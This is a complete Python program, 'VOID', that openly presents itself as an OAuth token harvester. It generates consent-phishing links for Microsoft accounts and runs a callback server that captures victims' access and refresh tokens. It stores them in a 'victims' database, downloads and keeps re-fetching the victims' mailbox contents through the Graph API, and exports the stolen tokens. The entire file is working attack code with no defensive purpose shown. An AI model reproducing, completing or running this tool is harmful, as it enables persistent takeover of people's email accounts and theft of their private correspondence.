# ═══════════════════════════════════════════════════════════════════════════════
# VOID - OAuth Token Harvester with Email Auto-Fetch
# FULLY FIXED VERSION - WORKING
# ═══════════════════════════════════════════════════════════════════════════════

import os
import sys
import json
import time
import logging
import sqlite3
import threading
import secrets
from datetime import datetime
from pathlib import Path
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs, urlencode

import requests
from rich.console import Console
from rich.table import Table
from rich.prompt import Prompt
from rich.panel import Panel

# ================== КОНФИГ ==================
CONFIG_FILE = Path("conf.txt")

def load_config():
    if not CONFIG_FILE.exists():
        with open(CONFIG_FILE, "w", encoding="utf-8-sig") as f:
            f.write("""client_id = YOUR_CLIENT_ID
client_secret = YOUR_CLIENT_SECRET
redirect_uri = http://localhost:8080/callback
scopes = openid offline_access Mail.Read Mail.ReadWrite""")
        print("[!] conf.txt created. Edit it and restart.")
        sys.exit(1)
    
    config = {}
    with open(CONFIG_FILE, "r", encoding="utf-8-sig") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#"):
                if "=" in line:
                    key, value = line.split("=", 1)
                    config[key.strip()] = value.strip()
    return config

CONFIG = load_config()
REQUIRED_KEYS = ["client_id", "client_secret", "redirect_uri"]
for key in REQUIRED_KEYS:
    if key not in CONFIG:
        print(f"Error: {key} not in conf.txt")
        sys.exit(1)

SCOPES = CONFIG.get("scopes", "openid offline_access Mail.Read Mail.ReadWrite").split()

# ================== ПУТИ ==================
BASE_DIR = Path(__file__).parent
DATA_DIR = BASE_DIR / "data"
LOGS_DIR = BASE_DIR / "logs"
EMAILS_DIR = BASE_DIR / "emails"
DATA_DIR.mkdir(exist_ok=True)
LOGS_DIR.mkdir(exist_ok=True)
EMAILS_DIR.mkdir(exist_ok=True)

DB_PATH = DATA_DIR / "void.db"

# ================== ЛОГИРОВАНИЕ ==================
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(LOGS_DIR / "void.log", encoding="utf-8"),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("VOID")

# ================== RICH CONSOLE ==================
console = Console()

# ================== БАЗА ДАННЫХ ==================
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            state TEXT PRIMARY KEY,
            timestamp REAL,
            email TEXT,
            name TEXT,
            access_token TEXT,
            refresh_token TEXT,
            expires_at REAL,
            last_fetch REAL,
            status TEXT DEFAULT 'pending'
        )
    """)
    conn.commit()
    conn.close()

def db_insert_victim(state: str):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT OR IGNORE INTO victims (state, timestamp, status) VALUES (?, ?, 'pending')",
                 (state, time.time()))
    conn.commit()
    conn.close()

def db_update_victim(state: str, **kwargs):
    conn = sqlite3.connect(DB_PATH)
    if kwargs:
        sets = ", ".join([f"{k}=?" for k in kwargs.keys()])
        values = list(kwargs.values()) + [state]
        conn.execute(f"UPDATE victims SET {sets} WHERE state=?", values)
    conn.commit()
    conn.close()

def get_all_active_victims():
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("SELECT email, refresh_token FROM victims WHERE refresh_token IS NOT NULL AND email IS NOT NULL")
    victims = cur.fetchall()
    conn.close()
    return victims

def update_last_fetch(email: str):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE victims SET last_fetch = ? WHERE email = ?", (time.time(), email))
    conn.commit()
    conn.close()

# ================== OAuth2 ==================
def generate_auth_url(state: str) -> str:
    params = {
        "client_id": CONFIG["client_id"],
        "response_type": "code",
        "redirect_uri": CONFIG["redirect_uri"],
        "response_mode": "query",
        "scope": " ".join(SCOPES),
        "state": state,
        "prompt": "consent"
    }
    query = urlencode(params)
    url = f"https://login.microsoftonline.com/common/oauth2/v2.0/authorize?{query}"
    logger.info(f"Generated auth URL: {url}")
    return url

def exchange_code_for_token(code: str):
    token_url = "https://login.microsoftonline.com/common/oauth2/v2.0/token"
    data = {
        "client_id": CONFIG["client_id"],
        "client_secret": CONFIG["client_secret"],
        "code": code,
        "redirect_uri": CONFIG["redirect_uri"],
        "grant_type": "authorization_code",
        "scope": " ".join(SCOPES)
    }
    try:
        resp = requests.post(token_url, data=data, timeout=30)
        if resp.status_code == 200:
            return resp.json()
        else:
            logger.error(f"Token exchange failed: {resp.status_code} - {resp.text[:500]}")
            return None
    except Exception as e:
        logger.error(f"Token exchange exception: {e}")
        return None

def refresh_access_token(refresh_token: str):
    token_url = "https://login.microsoftonline.com/common/oauth2/v2.0/token"
    data = {
        "client_id": CONFIG["client_id"],
        "client_secret": CONFIG["client_secret"],
        "grant_type": "refresh_token",
        "refresh_token": refresh_token,
        "scope": " ".join(SCOPES)
    }
    try:
        resp = requests.post(token_url, data=data, timeout=30)
        if resp.status_code == 200:
            return resp.json()
    except:
        pass
    return None

# ================== ВЫКАЧИВАНИЕ ПИСЕМ ==================
def fetch_and_save_emails(refresh_token: str, email: str):
    tokens = refresh_access_token(refresh_token)
    if not tokens or 'access_token' not in tokens:
        logger.error(f"Failed to refresh token for {email}")
        return 0

    access_token = tokens['access_token']
    headers = {"Authorization": f"Bearer {access_token}"}

    try:
        resp = requests.get(
            "https://graph.microsoft.com/v1.0/me/messages?$top=100&$select=id,subject,from,receivedDateTime,bodyPreview,body,toRecipients",
            headers=headers,
            timeout=60
        )

        if resp.status_code != 200:
            logger.error(f"Graph API error for {email}: {resp.status_code}")
            return 0

        messages = resp.json().get('value', [])

        safe_email = email.replace('@', '_').replace('.', '_')
        json_file = EMAILS_DIR / f"{safe_email}.json"
        txt_file = EMAILS_DIR / f"{safe_email}.txt"

        existing_ids = set()
        if json_file.exists():
            with open(json_file, 'r', encoding='utf-8') as f:
                try:
                    existing = json.load(f)
                    existing_ids = {msg.get('id') for msg in existing}
                except:
                    pass

        new_messages = [msg for msg in messages if msg.get('id') not in existing_ids]

        if not new_messages:
            logger.info(f"📭 No new emails for {email}")
            return 0

        all_messages = []
        if json_file.exists():
            with open(json_file, 'r', encoding='utf-8') as f:
                try:
                    all_messages = json.load(f)
                except:
                    pass
        all_messages.extend(new_messages)

        with open(json_file, 'w', encoding='utf-8') as f:
            json.dump(all_messages, f, ensure_ascii=False, indent=2)

        with open(txt_file, 'a', encoding='utf-8') as f:
            for msg in new_messages:
                f.write(f"\n{'='*70}\n")
                f.write(f"From: {msg.get('from', {}).get('emailAddress', {}).get('address', 'unknown')}\n")
                to_field = "unknown"
                if msg.get('toRecipients') and len(msg['toRecipients']) > 0:
                    to_field = msg['toRecipients'][0].get('emailAddress', {}).get('address', 'unknown')
                f.write(f"To: {to_field}\n")
                f.write(f"Subject: {msg.get('subject', 'No subject')}\n")
                f.write(f"Date: {msg.get('receivedDateTime', 'unknown')}\n")
                f.write(f"Preview: {msg.get('bodyPreview', '')[:500]}\n")
                body_content = msg.get('body', {}).get('content', '')
                if body_content and len(body_content) > 0:
                    f.write(f"Body: {body_content[:1000]}\n")
                f.write(f"{'='*70}\n")

        logger.info(f"📧 {email}: +{len(new_messages)} new emails (total: {len(all_messages)})")
        return len(new_messages)

    except Exception as e:
        logger.error(f"Fetch error for {email}: {e}")
        return 0

def fetch_all_victims_emails():
    victims = get_all_active_victims()
    if not victims:
        console.print("[red]No victims with refresh_token[/red]")
        return 0

    total = 0
    for email, refresh_token in victims:
        console.print(f"[yellow]Processing {email}...[/yellow]")
        count = fetch_and_save_emails(refresh_token, email)
        total += count
        update_last_fetch(email)

    return total

# ================== HTTP CALLBACK SERVER ==================
http_server = None

class CallbackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        
        if parsed.path != "/callback":
            self.send_response(404)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"404 Not Found")
            return
        
        params = parse_qs(parsed.query)
        code = params.get("code", [None])[0]
        state = params.get("state", [None])[0]
        error = params.get("error", [None])[0]
        
        if error:
            logger.error(f"Microsoft returned error: {error} - {params.get('error_description', [''])[0]}")
            self.send_response(400)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(f"Error: {error}".encode())
            return
        
        logger.info(f"Callback received - code: {bool(code)}, state: {bool(state)}")
        
        if not code or not state:
            self.send_response(400)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Missing code or state")
            return
        
        logger.info(f"Processing code for state {state[:16]}...")
        tokens = exchange_code_for_token(code)
        
        if not tokens:
            self.send_response(500)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Token exchange failed")
            return
        
        if "refresh_token" not in tokens:
            logger.error(f"No refresh_token in response. Keys: {tokens.keys()}")
            self.send_response(500)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"No refresh_token received")
            return
        
        headers = {"Authorization": f"Bearer {tokens['access_token']}"}
        try:
            me = requests.get("https://graph.microsoft.com/v1.0/me", headers=headers, timeout=30).json()
            email = me.get("userPrincipalName", me.get("mail", "unknown"))
            name = me.get("displayName", "unknown")
        except Exception as e:
            logger.error(f"Failed to get user info: {e}")
            email = "unknown"
            name = "unknown"
        
        db_update_victim(state,
                         email=email,
                         name=name,
                         access_token=tokens["access_token"],
                         refresh_token=tokens["refresh_token"],
                         expires_at=time.time() + tokens.get("expires_in", 3600),
                         status="completed")
        logger.info(f"✅ Victim: {email} ({name})")
        
        logger.info(f"📥 Fetching emails for {email}...")
        count = fetch_and_save_emails(tokens["refresh_token"], email)
        logger.info(f"📧 Saved {count} emails for {email}")
        
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(b"<html><body><h2>Access granted. You may close this window.</h2></body></html>")
    
    def log_message(self, format, *args):
        pass

def start_callback_server(port=8080):
    global http_server
    http_server = HTTPServer(("0.0.0.0", port), CallbackHandler)
    logger.info(f"Callback server listening on port {port}")
    http_server.serve_forever()

# ================== КОМАНДЫ ==================
def cmd_generate():
    state = secrets.token_hex(16)
    db_insert_victim(state)
    url = generate_auth_url(state)
    console.print(Panel(url, title="[bold green]Phishing Link[/bold green]", border_style="green"))
    console.print(f"[cyan]State:[/cyan] {state}")
    input("Press Enter to continue...")

def cmd_harvest():
    console.print("[yellow]Starting callback server...[/yellow]")
    try:
        start_callback_server()
    except KeyboardInterrupt:
        console.print("[red]Server stopped[/red]")

def cmd_list_victims():
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("SELECT state, email, name, status, datetime(timestamp, 'unixepoch'), last_fetch FROM victims ORDER BY timestamp DESC")
    rows = cur.fetchall()
    conn.close()

    if not rows:
        console.print("[red]No victims[/red]")
    else:
        table = Table(title="Victims")
        table.add_column("State (first 16)", style="cyan")
        table.add_column("Email", style="green")
        table.add_column("Name", style="yellow")
        table.add_column("Status", style="white")
        table.add_column("Date", style="dim")
        table.add_column("Last Fetch", style="dim")
        for row in rows:
            last_fetch = datetime.fromtimestamp(row[5]).strftime("%Y-%m-%d %H:%M") if row[5] else "never"
            table.add_row(row[0][:16], row[1] or "---", row[2] or "---", row[3], row[4], last_fetch)
        console.print(table)
    input("Press Enter to continue...")

def cmd_export():
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("SELECT state, email, name, refresh_token, access_token, status, datetime(timestamp, 'unixepoch') FROM victims")
    rows = cur.fetchall()
    conn.close()

    export_file = DATA_DIR / f"export_{int(time.time())}.json"
    with open(export_file, "w", encoding="utf-8") as f:
        json.dump([dict(zip(["state", "email", "name", "refresh_token", "access_token", "status", "timestamp"], row)) for row in rows], f, indent=2)
    console.print(f"[green]Exported to {export_file}[/green]")
    input("Press Enter to continue...")

def cmd_status():
    conn = sqlite3.connect(DB_PATH)
    total = conn.execute("SELECT COUNT(*) FROM victims").fetchone()[0]
    completed = conn.execute("SELECT COUNT(*) FROM victims WHERE status='completed'").fetchone()[0]
    pending = total - completed
    with_emails = conn.execute("SELECT COUNT(*) FROM victims WHERE email IS NOT NULL").fetchone()[0]
    conn.close()
    console.print(f"[bold]Total:[/bold] {total}")
    console.print(f"[green]Completed (gave tokens):[/green] {completed}")
    console.print(f"[yellow]Pending:[/yellow] {pending}")
    console.print(f"[cyan]Victims with email:[/cyan] {with_emails}")

    if EMAILS_DIR.exists():
        email_files = list(EMAILS_DIR.glob("*.json"))
        console.print(f"[magenta]Email files saved:[/magenta] {len(email_files)}")

    input("Press Enter to continue...")

def cmd_refresh_one():
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("SELECT state, refresh_token, email FROM victims WHERE refresh_token IS NOT NULL")
    victims = cur.fetchall()
    conn.close()

    if not victims:
        console.print("[red]No victims with refresh_token[/red]")
        input("Press Enter...")
        return

    for i, (state, rt, email) in enumerate(victims):
        console.print(f"{i+1}. {email or state[:16]}...")
    choice = Prompt.ask("Select victim", default="1")
    try:
        idx = int(choice) - 1
        state, rt, email = victims[idx]
    except:
        console.print("[red]Invalid[/red]")
        input("Press Enter...")
        return

    tokens = refresh_access_token(rt)
    if tokens:
        db_update_victim(state, access_token=tokens["access_token"], expires_at=time.time() + tokens.get("expires_in", 3600))
        console.print("[green]Token refreshed[/green]")
        if email:
            fetch_and_save_emails(rt, email)
    else:
        console.print("[red]Refresh failed[/red]")
    input("Press Enter...")

def cmd_refresh_all():
    conn = sqlite3.connect(DB_PATH)
    cur = conn.execute("SELECT state, refresh_token, email FROM victims WHERE refresh_token IS NOT NULL")
    victims = cur.fetchall()
    conn.close()

    for state, rt, email in victims:
        tokens = refresh_access_token(rt)
        if tokens:
            db_update_victim(state, access_token=tokens["access_token"], expires_at=time.time() + tokens.get("expires_in", 3600))
            console.print(f"[green]Refreshed {state[:16]}...[/green]")
        else:
            console.print(f"[red]Failed {state[:16]}...[/red]")
    input("Press Enter...")

def cmd_fetch_emails():
    console.print("[yellow]Fetching emails from all victims...[/yellow]")
    count = fetch_all_victims_emails()
    console.print(f"[green]Fetched {count} new emails total[/green]")
    console.print(f"[cyan]Check {EMAILS_DIR}/ folder[/cyan]")
    input("Press Enter...")

def cmd_list_emails():
    if not EMAILS_DIR.exists():
        console.print("[red]No emails folder[/red]")
        input("Press Enter...")
        return

    files = list(EMAILS_DIR.glob("*.txt"))
    if not files:
        console.print("[red]No email files found[/red]")
        input("Press Enter...")
        return

    table = Table(title="Saved Emails")
    table.add_column("File", style="cyan")
    table.add_column("Size", style="green")
    table.add_column("Modified", style="dim")

    for f in files:
        size = f.stat().st_size
        mtime = datetime.fromtimestamp(f.stat().st_mtime).strftime("%Y-%m-%d %H:%M")
        table.add_row(f.name, f"{size} bytes", mtime)

    console.print(table)
    input("Press Enter to continue...")

def cmd_view_email():
    if not EMAILS_DIR.exists():
        console.print("[red]No emails folder[/red]")
        input("Press Enter...")
        return

    files = list(EMAILS_DIR.glob("*.txt"))
    if not files:
        console.print("[red]No email files found[/red]")
        input("Press Enter...")
        return

    for i, f in enumerate(files):
        console.print(f"{i+1}. {f.name}")

    choice = Prompt.ask("Select file to view", default="1")
    try:
        idx = int(choice) - 1
        filename = files[idx]
    except:
        console.print("[red]Invalid[/red]")
        input("Press Enter...")
        return

    with open(filename, 'r', encoding='utf-8') as f:
        lines = f.readlines()
        last_lines = lines[-100:] if len(lines) > 100 else lines
        console.print("\n".join(last_lines))

    input("Press Enter to continue...")

auto_refresh_running = False
auto_refresh_thread = None

def auto_refresh_loop():
    global auto_refresh_running
    while auto_refresh_running:
        time.sleep(300)
        logger.info("Auto-refresh: fetching emails...")
        victims = get_all_active_victims()
        for email, rt in victims:
            fetch_and_save_emails(rt, email)
            update_last_fetch(email)

def cmd_auto_refresh():
    global auto_refresh_running, auto_refresh_thread
    if auto_refresh_running:
        console.print("[yellow]Already running[/yellow]")
    else:
        auto_refresh_running = True
        auto_refresh_thread = threading.Thread(target=auto_refresh_loop, daemon=True)
        auto_refresh_thread.start()
        console.print("[green]Auto-refresh started (every 5 minutes)[/green]")
    input("Press Enter...")

def cmd_stop_auto():
    global auto_refresh_running
    auto_refresh_running = False
    console.print("[red]Auto-refresh stopped[/red]")
    input("Press Enter...")

# ================== МЕНЮ ==================
def main_menu():
    while True:
        console.clear()
        console.print(Panel.fit("[bold cyan]VOID[/bold cyan] - OAuth Token Harvester with Email Auto-Fetch", border_style="cyan"))
        console.print("1. Generate phishing link (generate)")
        console.print("2. Harvest data with code (harvest)")
        console.print("3. List victims (victims)")
        console.print("4. Export all data (export)")
        console.print("5. Overall statistics (status)")
        console.print("6. Refresh token for one victim (refresh)")
        console.print("7. Refresh all tokens (refresh-all)")
        console.print("8. Fetch all emails from victims (fetch-emails)")
        console.print("9. List saved email files (list-emails)")
        console.print("10. View email content (view-email)")
        console.print("11. Start auto-refresh (auto-refresh)")
        console.print("12. Stop auto-refresh")
        console.print("0. Exit")

        choice = Prompt.ask("[bold yellow]Choose action[/bold yellow]", choices=[str(i) for i in range(0,13)], default="0")

        if choice == "0":
            break
        elif choice == "1":
            cmd_generate()
        elif choice == "2":
            cmd_harvest()
        elif choice == "3":
            cmd_list_victims()
        elif choice == "4":
            cmd_export()
        elif choice == "5":
            cmd_status()
        elif choice == "6":
            cmd_refresh_one()
        elif choice == "7":
            cmd_refresh_all()
        elif choice == "8":
            cmd_fetch_emails()
        elif choice == "9":
            cmd_list_emails()
        elif choice == "10":
            cmd_view_email()
        elif choice == "11":
            cmd_auto_refresh()
        elif choice == "12":
            cmd_stop_auto()

def main():
    init_db()
    try:
        main_menu()
    except KeyboardInterrupt:
        console.print("\n[red]Exiting...[/red]")
    except EOFError:
        console.print("\n[red]EOFError - run in interactive terminal or use screen[/red]")

if __name__ == "__main__":
    main()